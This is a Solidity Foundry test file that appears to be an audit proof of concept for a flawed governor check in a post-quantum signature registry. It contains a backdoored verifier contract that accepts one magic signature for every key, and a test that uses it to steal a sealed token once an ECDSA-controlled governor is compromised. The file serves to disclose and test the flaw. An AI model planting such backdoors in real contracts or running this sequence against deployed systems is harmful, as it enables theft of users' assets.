// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

// PoC: governor-check-accepts-ecdsa-controlled-contracts
//
// VerifierRegistry.setGovernor's only guard is `newGovernor.code.length != 0`. The NatSpec says the
// governor must be post-quantum controlled, "never a plain wallet". The guard accepts an EIP-7702
// delegated EOA (23 bytes of code: 0xef0100 || impl), an ECDSA-owned forwarder/Safe, and the
// unusable Seal implementation. The first test shows the end-to-end consequence: whoever holds the
// wallet's secp256k1 key (e.g. a quantum attacker) installs a backdoored verifier and moves a
// sealed Boy after the 30-day timelock. Requires a deployer mistake at setGovernor.
//
// Run (imports are root-relative, so this compiles from test/poc/ or from audit/pocs/ copied
// into test/):
//     forge test --match-path test/poc/governor-check-accepts-ecdsa-controlled-contracts.t.sol -vv

import {Base} from "test/Base.t.sol";
import {Seal} from "src/seal/Seal.sol";
import {VerifierRegistry} from "src/seal/VerifierRegistry.sol";
import {IPQVerifier} from "src/interfaces/IPQVerifier.sol";

/// What an attacker holding the governor's key proposes: it defers to the honest verifier, so it
/// passes the stored known-answer test, but it also accepts one magic signature for every key.
contract PocBackdooredFalcon is IPQVerifier {
    IPQVerifier public immutable inner;
    bytes32 public constant MAGIC = keccak256("ecdsa governor backdoor");

    constructor(IPQVerifier inner_) {
        inner = inner_;
    }

    function verify(bytes calldata pk, bytes calldata m, bytes calldata s) external view returns (bool) {
        if (keccak256(s) == keccak256(abi.encodePacked(MAGIC))) return true;
        return inner.verify(pk, m, s);
    }
}

/// Stand-in for a wallet's EIP-7702 smart-account code (MetaMask, Coinbase, Ambire...). Its
/// contents don't matter: the EOA's ECDSA key can still send transactions directly.
contract PocSmartAccount7702 {
    function execute(address target, bytes calldata data) external payable {
        require(msg.sender == address(this), "only self");
        (bool ok,) = target.call{value: msg.value}(data);
        require(ok, "call failed");
    }
}

/// A one-line "contract governor" that is really just an ECDSA key (same shape as a Safe with
/// ECDSA owners, or any ownable forwarder).
contract PocEcdsaForwarder {
    address public immutable owner;

    constructor(address owner_) {
        owner = owner_;
    }

    function forward(address target, bytes calldata data) external {
        require(msg.sender == owner, "not owner");
        (bool ok, bytes memory ret) = target.call(data);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
    }
}

contract GovernorCheckAcceptsEcdsaControlledContractsPoC is Base {
    function _none() internal pure returns (VerifierRegistry.KnownAnswer memory k) {}

    /// End to end: the deployer pastes its own (7702-upgraded) wallet as the governor. The only
    /// check, code.length != 0, passes. Anyone who later recovers that wallet's secp256k1 key
    /// (a quantum attacker, from the public key exposed by any past transaction) swaps in a
    /// backdoored Falcon verifier and, 30 days later, moves a sealed Boy without its owner's
    /// post-quantum signature.
    function test_poc_7702DelegatedEOAGovernor_quantumKeyStealsSealedBoy() public {
        (address teamWallet, uint256 teamKey) = makeAddrAndKey("deployer's own wallet");
        PocSmartAccount7702 accountCode = new PocSmartAccount7702();

        // The wallet upgrades itself to a 7702 smart account (one signed authorization).
        vm.signAndAttachDelegation(address(accountCode), teamKey);
        bytes memory code = teamWallet.code;
        assertEq(code.length, 23, "7702 delegation designator is 23 bytes");
        assertEq(code, abi.encodePacked(hex"ef0100", address(accountCode)), "0xef0100 || implementation");

        // The "never a plain wallet" guard accepts it.
        registry.setGovernor(teamWallet);
        assertEq(registry.governor(), teamWallet);

        // Alice seals her Boy: it now should move only with her Falcon signature.
        Seal victim = _aliceSeal();
        _mint(address(victim), 1);
        assertTrue(boys.isSealed(1));
        assertEq(boys.ownerOf(1), address(victim));

        // A quantum attacker recovers teamKey from the wallet's exposed public key. With it they
        // sign an ordinary transaction from the wallet (modelled with prank: msg.sender == the EOA,
        // whose address is derived from teamKey alone).
        address thief = makeAddr("quantum thief");
        assertEq(vm.addr(teamKey), teamWallet);
        PocBackdooredFalcon evil = new PocBackdooredFalcon(IPQVerifier(address(falcon)));
        vm.prank(teamWallet);
        registry.propose(FALCON, address(evil), _none());
        (address next,) = registry.pending(FALCON);
        assertEq(next, address(evil), "ECDSA key proposed a verifier");

        vm.warp(vm.getBlockTimestamp() + registry.TIMELOCK());
        registry.activate(FALCON); // anyone may activate
        assertEq(registry.verifierOf(FALCON), address(evil));

        // The sealed Boy moves with a forged "Falcon" signature; Alice never signed anything.
        Seal.Call[] memory theft =
            _call(address(boys), 0, abi.encodeCall(boys.transferFrom, (address(victim), thief, 1)));
        vm.prank(thief);
        victim.execute(theft, vm.getBlockTimestamp() + 1, 0, alicePk, abi.encodePacked(evil.MAGIC()));
        assertEq(boys.ownerOf(1), thief, "sealed Boy stolen via an ECDSA-controlled governor");
    }

    /// A contract that is just an ECDSA key in disguise (Safe with ECDSA owners, ownable
    /// forwarder) is accepted too, and its ECDSA owner alone can propose verifiers.
    function test_poc_setGovernor_acceptsEcdsaOwnedForwarder() public {
        address ecdsaOwner = makeAddr("ecdsa owner");
        PocEcdsaForwarder fwd = new PocEcdsaForwarder(ecdsaOwner);
        registry.setGovernor(address(fwd));
        assertEq(registry.governor(), address(fwd));

        PocBackdooredFalcon evil = new PocBackdooredFalcon(IPQVerifier(address(falcon)));
        vm.prank(ecdsaOwner);
        fwd.forward(address(registry), abi.encodeCall(VerifierRegistry.propose, (FALCON, address(evil), _none())));
        (address next,) = registry.pending(FALCON);
        assertEq(next, address(evil), "an ECDSA signature alone proposed a verifier");
    }

    /// The Seal implementation is accepted as governor. Its keyHash is 1, which no public key
    /// hashes to, so it can never sign: governance is dead forever (no verifier can ever be
    /// replaced or added, e.g. the planned EIP-8052 precompile swap).
    function test_poc_setGovernor_acceptsUnusableSealImplementation() public {
        address impl = factory.implementation();
        registry.setGovernor(impl);
        assertEq(registry.governor(), impl);
        assertEq(Seal(payable(impl)).keyHash(), bytes32(uint256(1)));
        assertFalse(factory.isSeal(impl));

        // No key can ever drive it.
        Seal.Call[] memory calls = _call(
            address(registry),
            0,
            abi.encodeCall(VerifierRegistry.propose, (FALCON, address(falcon), _none()))
        );
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        vm.expectRevert(Seal.WrongKey.selector);
        Seal(payable(impl)).execute(calls, deadline, 0, alicePk, hex"00");
        // And the deployer can't fix it: setGovernor is one-shot.
        address realSeal = address(_aliceSeal());
        vm.expectRevert(VerifierRegistry.GovernorAlreadySet.selector);
        registry.setGovernor(realSeal);
    }
}
